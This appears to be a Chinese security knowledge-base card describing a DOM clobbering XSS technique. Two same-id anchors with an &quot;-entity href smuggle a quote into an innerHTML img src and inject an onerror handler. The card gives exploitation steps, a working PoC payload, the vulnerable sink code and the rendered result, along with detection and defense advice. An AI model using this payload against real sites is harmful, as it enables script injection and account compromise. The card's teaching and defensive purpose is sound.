---
id: web-generic-xss-dom-clobbering-anchor-html-entity-quote-innerhtml
title: DOM Clobbering 锚 href 用 HTML 实体 &quot; 走私双引号注入 innerHTML 的 img src（URL 编码 %22 无效）
type: scenario
domain: web
path: web/generic/xss
technique: dom-clobbering-anchor-entity-quote-smuggling
tags:
- web
- xss
- dom-clobbering
- htmlcollection
- html-entity
- innerhtml
- named-property
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1211
  verified_at: '2026-12-14T03:46:15+08:00'
  notes: '已对照原文全文与图片核对：defaultAvatar 二层 HTMLCollection 劫持、href 用 &quot; 实体走私引号（%22 URL 编码无效报 ERR_FILE_NOT_FOUND）、Chrome 80 下 1: 前缀序列化为 %31: 后闭合 img src 注入 onerror，PoC 与渲染结果均与原文及截图一致。'
url: /docs/web/generic/xss/web-generic-xss-dom-clobbering-anchor-html-entity-quote-innerhtml/
draft: false
kb_aliases:
- '&quot; 实体走私引号'
- HTML 实体编码引号注入
- defaultAvatar 劫持
- avatar.avatar XSS
- 锚 href 闭合 img src
---

## 一句话结论

当页面把被 clobbered 的二层引用（如 `window.defaultAvatar.avatar`，取到攻击者锚元素）字符串化后拼进 innerHTML 的 HTML 属性时，在注入的 HTML 里用 `&quot;` 实体写双引号：HTML 解析阶段实体会解码成字面 `"` 存进锚的 href 内容属性，字符串化后原样带出，闭合 `img src` 注入 `onerror`；而用 URL 编码 `%22` 会保持百分号编码、无法闭合（浏览器报 net::ERR_FILE_NOT_FOUND）。原文在 Chrome 80 用 `1:` 前缀实测：`1:&quot;onerror=alert(1)//` 序列化为 `%31:"onerror=alert(1)//`，引号未被编码。

## 原理

- 两个同 `id` 的锚形成 HTMLCollection，`defaultAvatar.avatar` 经集合命名访问取到第二个锚元素；它被拼进 `<img src="...">` 时执行 HTMLAnchorElement 的字符串化（toString → href）。
- 注入阶段不能直接写裸 `"`（会提前闭合属性），因此把引号写成 HTML 实体 `&quot;`：浏览器解析属性值时做字符引用解码，锚的 href 内容属性里得到字面 `"`。
- URL 编码 `%22` 与 HTML 实体不同：它属于 URL 层的百分号编码，字符串化时不会解码回引号，因此拼出的 src 仍是 `%22`，无法闭合属性。
- 原文实测（Chrome 80）：`href="1:&quot;onerror=alert(1)//"` 的锚字符串化为 `%31:"onerror=alert(1)//`——非规范协议前缀 `1:` 的首字符被序列化成 `%31`，但双引号保持字面值；拼接后得到 `<img src="%31:"onerror=alert(1)//">`，`src` 为空/非法触发 `onerror`，尾部 `//` 吞掉残余引号。
- 该技巧与 `cid:` 等非特殊协议保留引号的做法互补：实体负责"让属性值里出现引号"，协议负责"字符串化时不再编码引号"；具体哪种前缀不编码引号随浏览器/版本而异，需实测。

## 触发条件

- 存在 HTML 注入点且净化器放行 `a` 的 `id`/`name`/`href`（如 DOMPurify 默认配置），过滤器不会解析/重写实体。
- 页面脚本使用未声明的二层全局引用（如 `window.defaultAvatar || {...}` 后读 `.avatar`），并把结果拼进 HTML 字符串交给 innerHTML。
- 注入在目标脚本执行前进入 DOM。

## 利用步骤

1. 审计脚本，找 `window.X || 默认对象` 后读取 `X.prop` 并拼入 innerHTML 的 sink。
2. 注入两个同 `id` 的锚：第一个占位，第二个 `name` 为目标属性名、`href` 为 `1:&quot;<payload>`。
3. 脚本字符串化锚得到含字面引号的值，闭合目标属性后注入事件处理器。
4. 触发渲染（如再发一条评论让列表重绘）执行 XSS。

## PoC

```html
<a id=defaultAvatar><a id=defaultAvatar name=avatar href="1:&quot;onerror=alert(1)//">
```

对应 sink（示意）：

```javascript
let defaultAvatar = window.defaultAvatar || {avatar: '/resources/images/avatarDefault.svg'};
let avatarImgHTML = '<img class="avatar" src="' + (comment.avatar ? escapeHTML(comment.avatar) : defaultAvatar.avatar) + '">';
divImgContainer.innerHTML = avatarImgHTML;
```

渲染结果（Chrome 80 实测）：

```html
<img class="avatar" src="%31:" onerror="alert(1)//">
```

## 变体与关联

- 编码变体：`&quot;` 换 `&#34;` 等数字实体等效；URL 编码 `%22` 无效。
- 协议变体：`cid:` 等非特殊协议在字符串化时保留引号，可与实体组合或替代（见关联卡）。
- 属性变体：同一手法可用于闭合任意 HTML 属性（src/href/value 等），不只 img src。
- 关联：[[web-generic-xss-dom-clobbering-htmlcollection-anchor-cid-quote-injection]]（同链路的 cid: 协议保留引号版本）；[[web-generic-xss-dom-clobbering-window-name-collision]]（命名属性基础）。
- 边界：非规范协议前缀的序列化行为随浏览器/版本变化（原文仅 Chrome 80），使用前需在目标浏览器验证引号是否保持字面值。

## 检测与防御

- 检测：注入内容含 `&quot;`/`&#34;` 与 `a id=... name=... href=...` 组合；运行期全局变量解析为 HTMLCollection/HTMLAnchorElement。
- 防御：变量 `const`/`let` 声明并模块化；拼接 HTML 前做类型检查与 HTML 转义；用 `textContent`/`setAttribute` 替代字符串拼接 innerHTML；净化禁止 `id`/`name` 属性；CSP/Trusted Types 作为纵深防御。
